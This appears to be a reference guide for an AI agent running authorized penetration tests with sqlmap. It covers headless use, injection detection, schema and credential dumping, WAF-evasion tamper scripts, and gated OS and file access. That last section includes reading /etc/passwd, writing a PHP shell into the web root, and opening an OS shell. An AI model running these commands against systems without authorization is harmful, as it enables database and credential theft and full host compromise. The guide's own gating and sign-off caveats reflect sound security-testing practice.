# sqlmap — automated SQLi confirmation & exploitation

Automates nearly every technique in the manual references (UNION / error / boolean-blind / time-blind / stacked / OOB), plus fingerprinting, enumeration, extraction, and (gated) OS/file access. Use to **confirm and scale** a suspected injection or sweep parameters; the manual references cover custom oracles, second-order flows and app-specific logic that sqlmap misses.

## Non-interactive first

sqlmap prompts by default; `exec`/jobs have no stdin, so an unanswered prompt hangs the call. Run it headless:

- `--user-agent "$UA"` — the engagement's browser; without it, and with no `User-Agent` in a `-r` file, sqlmap names
  itself in every request.
- `--batch` — never prompt; take the default for every question. **Mandatory here.**
- `--answers="quit=N,crack=N,dict=N"` — force specific answers where the default
  isn't what you want (e.g. don't stop, don't try to crack hashes inline).
- Redirect bulky runs to a workspace file and pull back slices, per the
  bulk-output convention:
  `sqlmap ... --batch -v2 > /workspace/tmp/sqlmap-<target>.log 2>&1` then
  `grep`/`tail` it — don't let a full dump flood context.
- `--flush-session` to discard cached results and re-test from scratch;
  sqlmap otherwise resumes from `~/.local/share/sqlmap/output/<host>/`.

## Target specification

The most reliable input is a **saved raw request** (from Burp / the proxy) — it carries method, headers, cookies, and body verbatim:

```bash
# raw request file; mark the exact injection point with *
sqlmap -r /workspace/tmp/req.txt --batch
sqlmap -r /workspace/tmp/req.txt -p id --batch          # test only param `id`
sqlmap -r /workspace/tmp/req.txt --batch --technique=BT  # restrict techniques
```

Ad-hoc targets:

```bash
sqlmap -u 'https://t/item?id=1' --batch
sqlmap -u 'https://t/login' --data='user=a&pass=b' -p user --batch
sqlmap -u 'https://t/item?id=1*' --batch                # `*` = inject exactly here
sqlmap -u 'https://t/item?id=1' --cookie='SESS=..' -H 'X-Api: k' --batch
```

`*` also reaches otherwise-untestable spots — URL path segments, inside a JSON/
header value, or a two-query/UNION-smuggle point — pairing with `--prefix`/
`--suffix` once the real query shape is known (see `references/exploitation.md`).

## Detection tuning: `--level` / `--risk`

- `--level 1..5` — how *widely* it looks. Higher levels add cookie, then header
  (User-Agent/Referer/Host), then more payload variants. Bump to `--level 5`
  before concluding "not injectable" when a header/cookie is the likely sink.
- `--risk 1..3` — how *dangerous* the payloads are. `--risk 3` adds `OR`-based
  and heavier time-based payloads. ⚠️ `OR`-based payloads can reach an
  UPDATE/DELETE that reuses the value (the skill-wide `OR 1=1` data-loss caveat)
  — treat `--risk 3` as a **loud/potentially-destructive** step: flag before running.
- `--dbms=mysql` (or mssql/postgresql/oracle/sqlite/…) to skip fingerprinting
  once you know the backend; `--technique=BEUSTQ` to pin techniques
  (B=boolean, E=error, U=union, S=stacked, T=time, Q=inline).

## Enumerate → extract

```bash
# who/where am I
sqlmap -r req.txt --batch --current-user --current-db --hostname --is-dba

# schema walk
sqlmap -r req.txt --batch --dbs
sqlmap -r req.txt --batch -D appdb --tables
sqlmap -r req.txt --batch -D appdb -T users --columns
sqlmap -r req.txt --batch -D appdb -T users -C username,password --dump

# targeted / bounded dumps (avoid --dump-all on a large DB — loud & slow)
sqlmap -r req.txt --batch -D appdb -T users --dump --where="id<50" --start=1 --stop=20

# creds & privs
sqlmap -r req.txt --batch --users --passwords --privileges --roles
```

## Blind optimization

Time/boolean-blind is slow — tune the oracle and parallelism:

- `--threads 10` — parallelize (bounded; respect a rate-sensitive target).
- `--time-sec 3` — time-blind delay; raise on a noisy/latent target to cut
  false positives, lower to speed up a stable one.
- `--string='Welcome'` / `--not-string='denied'` / `--code=200` — give the
  boolean oracle an explicit true/false signal when sqlmap's auto-diff is
  unreliable (mirrors the manual "false baseline" step).
- `--union-cols=1-20` / `--union-char=NULL` when auto column-count discovery fails.

## WAF / filter evasion

```bash
sqlmap -r req.txt --batch --tamper=space2comment,between,randomcase
sqlmap -r req.txt --batch --user-agent "$UA" --delay=1 --proxy=http://127.0.0.1:8080
sqlmap -r req.txt --batch --chunked            # split payload across chunked body
```

Common tampers by need: `space2comment`/`space2plus` (space filters), `between` (`>`/`=` filters), `charencode`/`charunicodeencode` (charset filters), `randomcase`/`equaltolike` (keyword filters), `apostrophemask` (quote filters). Stack only what the observed filter needs. `--proxy` routes through Burp; `--delay` reduces rate-based blocking.

## Second-order & hard-to-reach

Manual second-order method (seed, trigger every consumer, non-mutating concatenation proof) comes first: `injection-positions.md` §1. sqlmap needs the seed request and a trigger URL/request that reflects the effect.

```bash
# value injected on one request, triggered/reflected on another
sqlmap -r inject_req.txt --batch --second-url='https://t/profile'
sqlmap -r inject_req.txt --batch --second-req=/workspace/tmp/trigger_req.txt
```

## OS / file access — GATED (host-compromise path)

DBA-level (or specific-privilege) primitives that step past the web app onto the host. **Loud, high-impact, often destructive, usually beyond a pure web-app scope** — get sign-off before running any of these:

```bash
sqlmap -r req.txt --batch --file-read=/etc/passwd
sqlmap -r req.txt --batch --file-write=/workspace/tmp/sh.php --file-dest=/var/www/html/sh.php
sqlmap -r req.txt --batch --os-cmd='id'
sqlmap -r req.txt --batch --os-shell           # an os-shell prompt: run it in a session (session_open)
sqlmap -r req.txt --batch --sql-query='SELECT @@version'
```

These map to the manual DBMS shell/file primitives (MySQL `INTO OUTFILE`, MSSQL `xp_cmdshell`, PostgreSQL `COPY`/PL-langs) in `references/dbms-specific.md`. A confirmed one is a host-compromise finding; treat it per the SKILL's *Next steps*.
